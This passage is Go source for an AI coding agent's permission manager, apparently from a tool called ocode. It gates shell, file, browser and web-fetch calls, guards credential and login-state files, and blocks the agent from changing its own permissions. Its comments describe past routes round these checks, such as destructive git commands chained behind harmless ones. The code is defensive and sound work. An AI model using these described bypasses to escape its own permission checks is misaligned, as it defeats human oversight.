//
// A bash ask with no real command prefix (parse failure, a sensitive-path or
// content gate) has no rule worth persisting: offering "always this rule"
// there used to fall through to a tool-level `permissions.tools.bash = allow`,
// which blanket-approves every future shell command. Such asks are one-shot.
//
// pm supplies the workdir and allowed roots for interpreter script grants: the
// gate runs the same validation as PersistInterpreterScriptGrant so the choice
// is offered only when the save can actually succeed.
func (pm *PermissionManager) AlwaysRuleChoiceAvailable(req PermissionRequest) bool {
	// Elevation asks are human-only: no persisted rule may satisfy them.
	if IsElevationRequest(req) {
		return false
	}
	// A content ask has no rule to persist: approving it means "deliver THIS
	// result", and there is no rule that would make the next remote result safe.
	// Persisting anything here would silently convert a one-shot judgement into
	// a blanket allow.
	if req.Scope == PermissionScopeContent {
		return false
	}
	// A box start is one approval of one box: a persisted tool-level allow for
	// browser would auto-allow every other browser action, not the box.
	if IsBrowserBoxStartRequest(req) {
		return false
	}
	// A raw browser escape hatch runs page code or raw DevTools methods. One
	// approval must never persist as a tool-level allow for every browser action.
	if IsBrowserEscapeHatchRequest(req) {
		return false
	}
	// A login-state ask is one approval of one path: a persisted rule would reopen
	// the directory's other files for every later call.
	if IsLoginStateRequest(req) {
		return false
	}
	if req.ToolName == "bash" {
		// Out-of-workspace path asks persist the PATH ROOT, not a bash rule.
		if IsOutOfScopePathRequest(req) {
			return OutOfScopePathRoot(req) != ""
		}
		// Interpreter grants use the exact save validation: script_file only,
		// inside the allowed roots, not under temp, readable and valid UTF-8.
		if strings.HasPrefix(req.Prefix, "bash.interpreter.") {
			_, err := pm.interpreterScriptGrant(req.Command)
			return err == nil
		}
		if req.Scope != PermissionScopeBashPrefix || req.Prefix == "" {
			return false
		}
		// "sandbox.sensitive", "permission.escalation", … name a gate, not a
		// command: a persisted allow for one of them can never match.
		if IsSyntheticBashPrefix(req.Prefix) {
			return false
		}
		if strings.HasPrefix(req.Prefix, "git ") || req.Prefix == "git" {
			return false
		}
		if ShellControlKeywords[req.Prefix] {
			return false
		}
	}
	return true
}

// AnnotateAlwaysRule records the always-rule gate on an ask when it is built.
// The persisted sentinel then survives web reloads with the same flag the live
// event had, and interpreter asks also carry the approved script hash for the
// resolve-time unchanged check.
func (pm *PermissionManager) AnnotateAlwaysRule(req *PermissionRequest) {
	if req == nil {
		return
	}
	available := pm.AlwaysRuleChoiceAvailable(*req)
	req.AlwaysRuleAvailable = &available
	if available && strings.HasPrefix(req.Prefix, "bash.interpreter.") {
		if grant, err := pm.interpreterScriptGrant(req.Command); err == nil {
			req.InterpreterScriptSHA256 = grant.EntrypointSHA256
		}
	}
}

// ResolveBashPrefixChoice returns the bash prefix rule to persist for an
// always_rule decision. requested is the rule the dialog submitted; empty means
// "use the narrowest derived rule" (req.Prefix), which keeps older clients and
// the RC bridge working. A non-empty choice must be one the ask offered: its
// default prefix or one of the candidates carried on the request. Nothing is
// re-derived from the live command, so a hand-crafted resolve cannot persist a
// rule the dialog deliberately withheld.
func ResolveBashPrefixChoice(req PermissionRequest, requested string) (string, error) {
	requested = strings.TrimSpace(requested)
	if req.ToolName != "bash" || req.Scope != PermissionScopeBashPrefix {
		if requested != "" {
			return "", fmt.Errorf("prefix %q cannot be persisted for this request", requested)
		}
		return "", nil
	}
	if requested == "" {
		return req.Prefix, nil
	}
	if requested == req.Prefix || slices.Contains(req.PrefixCandidates, requested) {
		return requested, nil
	}
	if len(req.PrefixCandidates) == 0 {
		return "", fmt.Errorf("prefix %q cannot be persisted for this request", requested)
	}
	return "", fmt.Errorf("prefix %q was not offered for this request", requested)
}

// ContentAllowlistChoiceAvailable reports whether a content ask may offer
// "always skip the content check for this host", which appends the host to
// permissions.content_guard.allowed_urls. Only a webfetch ask with a parseable
// http(s) URL qualifies: an MCP or bash result has no host to list, and the
// entry would exempt nothing. It is deliberately separate from
// AlwaysRuleChoiceAvailable, which stays false for every content ask: this
// choice saves a content-guard entry, never a permission rule.
func ContentAllowlistChoiceAvailable(req PermissionRequest) bool {
	if req.Scope != PermissionScopeContent || req.ToolName != "webfetch" {
		return false
	}
	return WebfetchHostFromArgs(req.Args) != ""
}

// WebfetchHostFromArgs returns the lower-cased host of a webfetch call's url
// argument, or "" when the args carry no parseable http(s) URL. It is the entry
// a content-allowlist decision saves; the dialog never supplies the value.
func WebfetchHostFromArgs(args json.RawMessage) string {
	var params struct {
		URL string `json:"url"`
	}
	if err := json.Unmarshal(args, &params); err != nil {
		return ""
	}
	u, err := url.Parse(strings.TrimSpace(params.URL))
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return ""
	}
	// NormalizeAllowedHost strips a trailing dot and the IPv6 brackets, so the
	// saved entry matches what urlAllowedBy compares. An IP host normalises to
	// itself; it is saved like any other host.
	return NormalizeAllowedHost(u.Hostname())
}

// AlwaysToolChoiceAvailable reports whether the "always allow this tool"
// choice may be offered for req. The bash tool is excluded: a tool-level
// allow blanket-approves every future shell command from one prompt, which
// is too broad to surface as a single click.
func AlwaysToolChoiceAvailable(req PermissionRequest) bool {
	// Same reasoning as AlwaysRuleChoiceAvailable: a tool-level allow would let
	// one approval exempt every future result from the same tool, which is the
	// opposite of what "deliver this one" means.
	if req.Scope == PermissionScopeContent {
		return false
	}
	if IsBrowserBoxStartRequest(req) {
		return false
	}
	if IsBrowserEscapeHatchRequest(req) {
		return false
	}
	if IsLoginStateRequest(req) {
		return false
	}
	return req.ToolName != "bash"
}

func NewPermissionManager() *PermissionManager {
	pm := &PermissionManager{mode: PermissionModeNormal}
	// Seed the copy-on-write tables explicitly (see cowMap.init for why this is
	// not a struct literal).
	pm.rules.init(nil)
	pm.userConfirmedRules.init(nil)
	pm.patterns.init(nil)
	pm.pathPatterns.init(nil)
	pm.webfetchDomains.init(nil)
	pm.allowedHosts.init(nil)
	pm.contentGuardAllowedURLs.init(nil)
	pm.bashPrefixes.init(nil)
	pm.bashAutoAllow.init(bashAutoAllowPrefixes)
	pm.bashPrefixModes.init(bashAutoAllowDefaultModes)
	// Read-only tools ride allow by default. rgrep is pre-registered here
	// even though tool registration is conditional on rg availability
	// (see LoadBuiltins): harmless when rg is missing, and keeps the
	// rule table total (mirrors the ast/ast_grep opt-ins).
	readOnlyDefaults := []string{"read", "glob", "grep", "rgrep", "list", "lsp", "lsp_diagnostics", "skill", "load_skill", "question", "ui_render", "ui_ask", "todoread", "todowrite", "todo_update", "advisor", "task", "task_status", "agent_status", "repo_overview", "plan_enter", "plan_exit", "wait", "bash_output", "kill_shell", "list_processes", "ocr", "cron", "sqlite_schema", "sqlite_query", "viewer_state"}
	defaultRules := make(map[string]PermissionLevel, len(readOnlyDefaults))
	for _, name := range readOnlyDefaults {
		defaultRules[name] = PermissionAllow
	}
	pm.rules.set(defaultRules)
	for _, name := range []string{"write", "edit", "multiedit", "multi_file_edit", "replace_lines", "apply_patch", "format", "imagegen", "videogen", "audiogen", "browser_run"} {
		pm.SetRule(name, PermissionAllow)
	}
	for _, name := range []string{"delete", "bash", "webfetch", "websearch", "repo_clone", "mcp_*", "computer", "window", "browser", "sqlite_exec"} {
		pm.SetRule(name, PermissionAsk)
	}
	// No bash prefixes are banned by default — bans are opt-in via
	// `/ban add <prefix>`. The `sed` special-casing below (compound-command
	// parsing) applies to any sed rule a user configures.
	// Adhere to Claude Code's .claude/settings.json allow/ask permissions (its
	// deny list is deliberately not honoured; bans are ocode's own): load global
	// user rules now; project-specific rules are added when workDir is set via
	// SetWorkDir (covers /cd, desktop project switches, and per-session roots).
	pm.LoadClaudePermissions(pm.workDir)
	return pm
}

func (pm *PermissionManager) Check(toolName string) PermissionLevel {
	if level, ok := pm.rules.get(toolName); ok {
		return level
	}

	for _, p := range pm.patterns.load() {
		if matchPattern(p.pattern, toolName) {
			return p.level
		}
	}

	return PermissionAsk
}

func (pm *PermissionManager) LoadFromConfig(cfg map[string]interface{}) {
	if cfg == nil {
		return
	}
	for toolName, val := range cfg {
		switch v := val.(type) {
		case string:
			pm.SetRule(toolName, PermissionLevel(v))
		case map[string]interface{}:
			for pattern, levelVal := range v {
				if levelStr, ok := levelVal.(string); ok {
					level := PermissionLevel(levelStr)
					if validPermissionLevel(level) {
						pm.SetPathRule(toolName, pattern, level)
					}
				}
			}
		}
	}
}

func (pm *PermissionManager) LoadFromOcode(cfg config.PermissionConfig) {
	if cfg.Mode != "" {
		pm.SetMode(PermissionMode(cfg.Mode))
	}
	pm.SetAutoPermissionConfig(cfg.Auto)
	pm.SetAllowedHosts(cfg.AllowedHosts)
	if cfg.ContentGuard != nil {
		pm.SetContentGuardAllowedURLs(cfg.ContentGuard.AllowedURLs)
	} else {
		pm.SetContentGuardAllowedURLs(nil)
	}
	pm.SetContentGuardBrowserEnabled(cfg.ContentGuard.BrowserGuardEnabled())
	for k, v := range cfg.Tools {
		level := PermissionLevel(v)
		if validPermissionLevel(level) {
			pm.SetRule(k, level)
		}
	}
	for k, v := range cfg.Bash.Prefixes {
		level := PermissionLevel(v)
		if validPermissionLevel(level) {
			pm.SetBashPrefixRule(k, level)
		}
	}
	for _, prefix := range cfg.Bash.AutoAllowPrefixes {
		prefix = strings.TrimSpace(prefix)
		if prefix == "" {
			continue
		}
		pm.bashAutoAllow.mutate(func(m map[string]bool) { m[prefix] = true })
		if _, ok := pm.bashPrefixModes.get(prefix); !ok {
			pm.bashPrefixModes.mutate(func(m map[string]string) { m[prefix] = bashPrefixModeReadOnly })
		}
	}
	for prefix, mode := range cfg.Bash.PrefixModes {
		mode = strings.TrimSpace(mode)
		if mode != bashPrefixModeReadOnly && mode != bashPrefixModeMutating && mode != bashPrefixModeNever {
			continue
		}
		pm.bashPrefixModes.mutate(func(m map[string]string) { m[prefix] = mode })
	}
}

func (pm *PermissionManager) Decide(toolName string, args json.RawMessage) PermissionDecision {
	return pm.decide(toolName, args, true)
}

// decide is Decide. With persist false it writes no rule: it skips the file-rule
// refresh and the in-root allow write. A judge's read of the rules uses it. The
// ask that led to that read already ran the refresh.
func (pm *PermissionManager) decide(toolName string, args json.RawMessage, persist bool) PermissionDecision {
	// A browser URL that may never be opened is refused before any mode
	// shortcut, so YOLO, sandbox and locked all see the same refusal.
	if toolName == "browser" {
		if dec, refused := pm.browserURLRefusal(args); refused {
			return dec
		}
	}
	// A webfetch or browser navigation to the local server's self-escalation
	// routes asks in every mode, like the bash guard in decideSingleCommand.
	if dec, ok := localAPIEscalation(toolName, args); ok && pm.localAPIGuardReaches(toolName) {
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (local API self-escalation): tool=%s", toolName))
		return dec
	}
	if persist {
		pm.refreshFileRules()
	}
	pm.emitDebug("perm", fmt.Sprintf("Decide: tool=%s mode=%s", toolName, pm.mode))
	if toolName == "read" {
		path := extractPathFromArgs(toolName, args)
		if path != "" {
			exists, err := targetExists(pm, path)
			if !exists && errors.Is(err, os.ErrNotExist) {
				resolved := resolvePath(path, pm.relBase())
				// macOS screenshot filenames contain U+202F before AM/PM and
				// models routinely re-emit it as an ASCII space. Recover the
				// sibling before treating the target as missing; the read tool
				// applies the same recovery, so an allowed call reads the file.
				res := tool.ResolveReadTarget(resolved, 0)
				if res.Exists {
					pm.emitDebug("perm", fmt.Sprintf("Decide: read target recovered via unicode-space variant: tool=%s path=%s resolved=%s", toolName, path, res.Path))
				} else {
					reason := fmt.Sprintf("read target does not exist: %s — resolved to %s", path, resolved)
					if res.Hint != "" {
						reason += "; " + res.Hint
					}
					pm.emitDebug("perm", fmt.Sprintf("Decide DENY (read: target does not exist): tool=%s path=%s resolved=%s", toolName, path, resolved))
					return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: reason}
				}
			}
		}
	}
	if pm.mode == PermissionModeLocked {
		if isReadOnlyTool(toolName) {
			// Login-state data (cookies, storage) must never reach a model
			// request, so even a read-only tool is refused on it in locked mode.
			if hit := pm.loginStateToolHit(toolName, args); hit != "" {
				pm.emitDebug("perm", fmt.Sprintf("Decide DENY (locked, login-state): tool=%s path=%s", toolName, hit))
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: "locked permission mode: browser login-state data is never readable: " + hit}
			}
			pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (locked, read-only): tool=%s", toolName))
			return PermissionDecision{Level: PermissionAllow}
		}
		pm.emitDebug("perm", fmt.Sprintf("Decide DENY (locked, not read-only): tool=%s", toolName))
		return PermissionDecision{Level: PermissionDeny, DenyReason: "locked permission mode permits read/search tools only"}
	}

	if toolName == "bash" {
		command := bashCommand(args)
		if isHardBlockedCommand(command) {
			pm.emitDebug("perm", fmt.Sprintf("Decide DENY (hard-blocked): tool=bash command=%q", command))
			return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: "hard-blocked shell command"}
		}
		// A leading sudo/su is ALWAYS a human ask. Check the raw head before
		// wrapper peeling: sudo is a transparent wrapper, so a peeled view would
		// drop it and let the wrapped command take an automatic allow path. This
		// sits above every auto path (allow rules, persisted prefixes, YOLO,
		// sandbox and the judge) so none of them can satisfy an elevation ask.
		if elevCmd, elevated := leadingElevationCommand(command); elevated {
			req := bashPermissionRequest(args, command, "permission.elevation", nil)
			req.NeedsPassword = runtime.GOOS != "windows"
			req.ElevationCommand = elevCmd
			pm.emitDebug("perm", fmt.Sprintf("Decide ASK (elevation): tool=bash command=%q", command))
			return PermissionDecision{Level: PermissionAsk, Request: req}
		}
		if parsed, err := parseShellCommandLine(command); err == nil {
			for i := range parsed {
				if reason := dangerousRmReasonIn(pm, parsed, i); reason != "" {
					pm.emitDebug("perm", fmt.Sprintf("Decide ASK (dangerous rm): tool=bash command=%q reason=%s", command, reason))
					return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "rm", BashPrefixCandidates(command))}
				}
			}
		}
		// Self-escalation guard (mode-independent, INDEX Decision 8): the agent
		// must not silently shortcut its own permissions by editing the files
		// that define them, or by flipping its mode/rules via the local server.
		// This sits ABOVE the YOLO/sandbox auto-allow shortcuts (like the
		// hard-block layer) so it applies in every mode. Writes to
		// permission-defining targets resolve to Ask → routed through the
		// auto-permission judge when auto is on, else a human prompt.
		if pm.isPermissionEscalation(command) {
			return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "permission.escalation", nil)}
		}
		if pm.mode == PermissionModeYOLO {
			pm.emitDebug("perm", "Decide ALLOW (yolo): tool=bash")
			return PermissionDecision{Level: PermissionAllow}
		}
		// Browser login-state data (normal and sandbox): any line that names the
		// login-state directory asks, whatever its command. The synthetic
		// "permission." prefix can never match a persisted command rule, and it
		// sits above the allow rules and the sandbox auto-allow. Yolo returned
		// above, so it stays an allow, as auth.json is.
		if hit := pm.loginStateBashHit(command); hit != "" {
			pm.emitDebug("perm", fmt.Sprintf("Decide ASK (login-state): tool=bash target=%s", hit))
			return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "permission.login_state", nil)}
		}
		// Sandbox = YOLO's prompt-bypass plus OS write-confinement: allow
		// (the bash builder wraps the command so writes outside the writable
		// roots fail at the OS level). Hard blocks and dangerous-rm still win,
		// having returned above. Only when the OS has a backend — on Windows
		// sandbox degrades to normal (asks).
		//
		// The sensitive set (auth.json, ocode config-dir writes, ~/.ssh,
		// .env) stays authoritative in sandbox (Decision 3/9): it is ASK, NOT
		// auto-allowed. The OS write-wall does not protect it — auth.json/ssh
		// are readable globally and config/.env live in writable roots — so the
		// permission layer must. Reroutes to the auto-permission judge when auto
		// is on, else a human prompt (sandbox never disables auto). Ordinary
		// shared/project writes under the data dir auto-allow; only auth.json,
		// the browser login-state tree and the cloud connector store (reads
		// included) stay Ask.
		if pm.mode == PermissionModeSandbox {
			// Per-constituent sandbox gate. The blanket OS-wrapped auto-allow
			// below is reached before the compound parser at the tail of this
			// bash branch, so the whole-command checks here are the only ones
			// that run — and IsHarmfulBashCommand / isHarmfulForceCommand both
			// require fields[0]=="git" (see gitSubcommandIndexSkippingC), so a
			// destructive git form behind a benign first word
			// ("cd repo && git stash") slips through. Parse here and apply the
			// hard policy gates per fragment, so neither a destructive git form
			// nor an explicit user ban can ride the sandbox auto-allow.
			// A quoted heredoc feeding a non-shell consumer is inert stdin:
			// its body is dropped so markdown backticks or `$x` in a Python
			// body are not read as commands (see sandboxGateParseTarget).
			parsed, perr := parseShellCommandLine(sandboxGateParseTarget(command))
			if perr == nil {
				// Integer assignments from every fragment, PLUS a scan of the raw
				// line: parseShellCommandLine discards the `for p in 8080 4096`
				// header that proves a loop variable numeric, so the fragments
				// alone cannot see it.
				sandboxLineVars := wholeLineNumericVars(sandboxGateParseTarget(command), command)
				for _, c := range parsed {
					sub := rebuildCommandLine(c.cmdWords)
					if sub == "" {
						continue
					}
					// Explicit user bans ("/ban add git stash" →
					// permissions.bash.prefixes["git stash"]="deny") are hard
					// policy and win here just as they do in
					// decideSingleCommand. Before this gate sandbox returned
					// Allow before the compound parser, so a banned prefix was
					// silently auto-allowed (and a banned form hidden behind
					// `cd X && …` was never even looked at).
					if denied, ok := pm.matchBashPrefixRule(c.cmdWords, PermissionDeny); ok {
						pm.emitDebug("perm", fmt.Sprintf("Decide DENY (sandbox banned prefix): prefix=%s command=%q", denied, sub))
						return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: fmt.Sprintf("user-defined bash ban %q", denied)}
					}
					// Destructive git subcommand families (git stash,
					// git checkout, git reset, git clean, git restore,
					// git switch — see harmfulBashPrefixes) must not ride the
					// sandbox auto-allow. The OS write-wall confines file writes
					// to classified roots, but these commands mutate the repo
					// (history rewrite, branch switch, stash create/drop,
					// untracked removal) entirely within the allowed workdir —
					// the write-wall is blind to them. Read-only stash
					// inspection forms ("git stash list"/"show") are excluded
					// from IsHarmfulBashCommand and still auto-allow below.
					if isExfiltrationRiskBashWithVars(sub, sandboxLineVars) {
						pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox exfiltration risk): tool=bash command=%q", sub))
						return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.exfiltration_risk", nil)}
					}
					if isHarmfulBashCommandWithVars(sub, sandboxLineVars) {
						pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox harmful git): tool=bash command=%q", sub))
						return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.harmful_git", nil)}
					}
					// "$g stash" / "$(which git) stash": the binary is a
					// shell expansion the static gates cannot see through,
					// so it must not ride the OS-wrapped auto-allow.
					if isOpaqueCommandHead(c.cmdWords) {
						pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox opaque command): tool=bash command=%q", sub))
						return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.opaque_command", nil)}
					}
					if isHarmfulForceCommand(sub) {
						pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox harmful force): tool=bash command=%q", sub))
						return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.harmful_force", nil)}
					}
				}
			} else {
				// Parse failure: fall back to the whole-command forms so a
				// malformed line still cannot auto-allow a harmful form that
				// starts with git.
				if isHarmfulForceCommand(command) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox harmful force): tool=bash command=%q", command))
					return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.harmful_force", nil)}
				}
				if isExfiltrationRiskBash(command) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox exfiltration risk): tool=bash command=%q", command))
					return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.exfiltration_risk", nil)}
				}
				if IsHarmfulBashCommand(command) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ASK (sandbox harmful git): tool=bash command=%q", command))
					return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "sandbox.harmful_git", nil)}
				}
			}
			if sd := pm.sensitiveSandboxDecision(command, args); sd != nil {
				return *sd
			}
			if sandboxSupported() {
				pm.emitDebug("perm", "Decide ALLOW (sandbox, OS-wrapped): tool=bash")
				return PermissionDecision{Level: PermissionAllow}
			}
		}

		// Read-only velo inspection on an enabled project is content-addressed
		// and cannot write, so auto-allow it in normal mode. The trust boundary
		// is the resolved binary: it must be the exact velo path and must not
		// live under a root the agent can write, or a cloned repo could ship a
		// binary and get it auto-run. Everything else (restore, watch, unknown
		// flags, out-of-root paths) still falls through to the ask path.
		if isVeloReadOnlyCommand(pm, command) {
			// An explicit user ban on the velo verb or on the resolved path wins
			// over the read-only auto-allow, exactly as it does in
			// decideSingleCommand. matchBashPrefixRule reduces the binary to its
			// basename (catching "velo status"), while the literal match catches a
			// ban keyed on the full resolved path.
			words := strings.Fields(command)
			if denied, ok := pm.matchBashPrefixRule(words, PermissionDeny); ok {
				pm.emitDebug("perm", fmt.Sprintf("Decide DENY (banned velo prefix): prefix=%s command=%q", denied, command))
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: fmt.Sprintf("user-defined bash ban %q", denied)}
			}
			if denied, ok := pm.matchBashPrefixRuleWords(words, PermissionDeny); ok {
				pm.emitDebug("perm", fmt.Sprintf("Decide DENY (banned velo path): prefix=%s command=%q", denied, command))
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: fmt.Sprintf("user-defined bash ban %q", denied)}
			}
			// A tool-level bash deny wins over the read-only auto-allow, exactly
			// as the tool rule does for every other bash command in
			// decideSingleCommand.
			if pm.Check("bash") == PermissionDeny {
				pm.emitDebug("perm", "Decide DENY (velo read-only, tool rule): tool=bash")
				return PermissionDecision{Level: PermissionDeny, DenyReason: "permissions.tools.bash = deny"}
			}
			pm.emitDebug("perm", "Decide ALLOW (velo read-only): tool=bash")
			return PermissionDecision{Level: PermissionAllow}
		}

		// Interpreter executions (python3 << EOF, node -e "...", etc.) are
		// handled by the structured LLM interpreter path, not the per-token
		// prefix checker. Routing them here avoids noisy per-line ASK decisions
		// from heredoc body content being tokenized as separate commands.
		if ie, ok := classifyInterpreterExecution(command, pm.effectiveActiveWorkDir()); ok &&
			(ie.SourceMode == "heredoc" || ie.SourceMode == "inline_eval" || ie.SourceMode == "script_file" || ie.SourceMode == "stdin_pipe") {
			pm.emitDebug("perm", fmt.Sprintf("Decide ASK (interpreter): lang=%s mode=%s", ie.Language, ie.SourceMode))
			return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "bash.interpreter."+ie.Language, nil)}
		}

		// Parse the compound command. Strip heredoc bodies first so their
		// content lines (e.g. Go source inside `cat > file << 'EOF'`) are not
		// tokenized as separate shell commands by the newline→';' rule.
		parseTarget := command
		if header, docs := extractHeredocs(command); len(docs) > 0 {
			parseTarget = header
		}
		parsedCmds, err := parseShellCommandLine(parseTarget)
		if err != nil {
			// Parsing error (unbalanced quotes, etc.): fallback to asking for safety
			level := pm.Check(toolName)
			if level == PermissionAsk {
				return PermissionDecision{Level: PermissionAsk, Request: bashPermissionRequest(args, command, "", nil)}
			}
			if level == PermissionDeny {
				return PermissionDecision{Level: level, DenyReason: "permissions.tools.bash = deny"}
			}
			return PermissionDecision{Level: level}
		}

		// Integer assignments from every fragment of this line, PLUS a scan of
		// the raw line. parseShellCommandLine lifts "p=8080" into its own
		// fragment's envVars and drops a `for p in 8080 4096` header entirely,
		// so a loopback URL in a later fragment cannot see the assignment (or
		// the numeric list) its "$p" depends on without this.
		lineNumericVars := wholeLineNumericVars(parseTarget, command)

		// Evaluate each constituent command, environment variable, and redirection
		var finalDecision *PermissionDecision
		for _, cmd := range parsedCmds {
			dec := pm.decideSingleCommand(args, cmd, lineNumericVars, persist)
			if dec.Level == PermissionDeny {
				return dec
			}
			if dec.Level == PermissionAsk {
				// Keep track of the first Ask decision to return if none are Deny
				if finalDecision == nil {
					finalDecision = &dec
				}
			}
		}

		if finalDecision != nil {
			return *finalDecision
		}
		pm.emitDebug("perm", "Decide ALLOW (bash, no ask/deny): tool=bash")
		return PermissionDecision{Level: PermissionAllow}
	}

	// Self-escalation guard for write tools (mode-independent, above the YOLO and
	// path-tool auto-allows): <GlobalDataDir>/velo.json decides which project
	// roots watch and which binary runs, so an agent write there could enable a
	// watcher or repoint it at a binary it controls. The bash guard covers the
	// shell route; this covers write/edit/apply_patch. Ask here routes through the
	// auto-permission judge when auto is on, else a human prompt.
	if target := pm.veloConfigWriteTarget(toolName, args); target != "" {
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (velo config write): tool=%s path=%s", toolName, target))
		return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
			ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".velo_config",
		}}
	}

	// Claude Code auto-memory guard (mode-independent, same pattern as the
	// velo guard above): ocode injects <claudeConfigDir>/projects/<enc>/
	// memory/MEMORY.md into the prompt read-only, so a silent write there
	// would steer future turns. The bash route is covered by
	// isPermissionConfigTarget via escalationWriteTarget.
	if target := pm.claudeMemoryWriteTarget(toolName, args); target != "" {
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (claude memory write): tool=%s path=%s", toolName, target))
		return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
			ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".claude_memory",
		}}
	}

	// Desktop port-file guard (mode-independent, same pattern as the Claude-memory
	// guard): the port file is trusted as the port the shell listens on, so a
	// silent rewrite would move the loopback proof. The bash route is covered by
	// isPermissionConfigTarget via escalationWriteTarget.
	if target := pm.writeToolTargetMatching(toolName, args, isDesktopPortTarget); target != "" {
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (desktop port write): tool=%s path=%s", toolName, target))
		return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
			ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".desktop_port",
		}}
	}

	// Cloud-connector guard (mode-independent, beside the velo guard): the
	// cloud-connectors directory holds OAuth tokens and static storage keys, so a
	// write there asks in every mode, yolo included. The bash route is covered by
	// isPermissionConfigTarget via escalationWriteTarget.
	if target := pm.writeToolTargetMatching(toolName, args, isCloudConnectorPath); target != "" {
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (cloud connector write): tool=%s path=%s", toolName, target))
		return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
			ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".cloud_connectors",
		}}
	}

	if pm.mode == PermissionModeYOLO {
		pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (yolo): tool=%s", toolName))
		return PermissionDecision{Level: PermissionAllow}
	}

	// Browser login-state files: checked for EVERY tool, before path-pattern
	// allows, tool rules and the user-confirmed bypass below, so no persisted
	// rule can reopen them and a media/OCR tool cannot carry a state file to a
	// provider. A user deny pattern on the path still denies. Every mode except
	// yolo reaches this check, and yolo mirrors auth.json (allow).
	if hit := pm.loginStateToolHit(toolName, args); hit != "" {
		if pm.CheckPathPatterns(toolName, hit) == PermissionDeny {
			return PermissionDecision{Level: PermissionDeny, DenyReason: fmt.Sprintf("path pattern rule denies %s", hit)}
		}
		pm.emitDebug("perm", fmt.Sprintf("Decide ASK (login-state): tool=%s path=%s", toolName, hit))
		return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
			ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".login_state",
		}}
	}

	if pathScopedTools[toolName] {
		path := extractPathFromArgs(toolName, args)
		if path != "" {
			// Check path-based permission patterns first (e.g., opencode.json
			// "permission" entries with glob patterns). An explicit "allow" or
			// "deny" overrides the normal workdir/sensitive checks.
			if level := pm.CheckPathPatterns(toolName, path); level != "" {
				if level == PermissionAsk {
					pm.emitDebug("perm", fmt.Sprintf("Decide ASK (path pattern): tool=%s path=%s", toolName, path))
					return PermissionDecision{Level: PermissionAsk, Request: &PermissionRequest{
						ToolName: toolName, Args: args, Scope: PermissionScopeTool, Rule: "tool." + toolName + ".path_pattern",
					}}
				}
				pm.emitDebug("perm", fmt.Sprintf("Decide %s (path pattern): tool=%s path=%s", level, toolName, path))
				if level == PermissionDeny {
					return PermissionDecision{Level: level, DenyReason: fmt.Sprintf("path pattern rule denies %s", path)}
				}
				return PermissionDecision{Level: level}
			}
			// An explicit tool-level deny is authoritative for path-scoped tools
			// too. This branch used to return before the tool-rule lookup at the
			// bottom of Decide, so a configured `permissions.tools.<tool> = "deny"`
			// (delete, write, …) was silently ignored. A user deny is a deliberate
			// policy stop: mark it HardDeny so the auto-permission judge can never
			// second-guess it.
			if lvl := pm.Check(toolName); lvl == PermissionDeny {
				pm.emitDebug("perm", fmt.Sprintf("Decide DENY (tool rule): tool=%s path=%s", toolName, path))
				return PermissionDecision{Level: PermissionDeny, HardDeny: true, DenyReason: fmt.Sprintf("permissions.tools.%s = deny", toolName)}
			}
			// Relative paths and glob patterns (non-absolute) are implicitly within workDir.
			// Use isWithinAllowedScope (not isWithinWorkDir) so extra_allowed_paths
			// persisted via "always allow this path" are respected for all tools, not
			// just read-only ones.
			if filepath.IsAbs(path) && !isWithinAllowedScope(pm, path) {
				// Temp directories are always allowed (cross-platform)
				if isTempDir(path) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (temp dir): tool=%s path=%s", toolName, path))
					return PermissionDecision{Level: PermissionAllow}
				}
				// Managed cache dirs (tool-results + cloned-repo cache) are always
				// allowed for read operations — they contain ocode's own state.
				if isReadOnlyTool(toolName) && isWithinAllowedScope(pm, path) {
					pm.emitDebug("perm", fmt.Sprintf("Decide ALLOW (allowed scope, read-only): tool=%s path=%s", toolName, path))
					return PermissionDecision{Level: PermissionAllow}
				}
				// Read-only tools on immutable, developer-trusted roots (the Go
				// module cache, written 0444 and content-addressed) are benign —
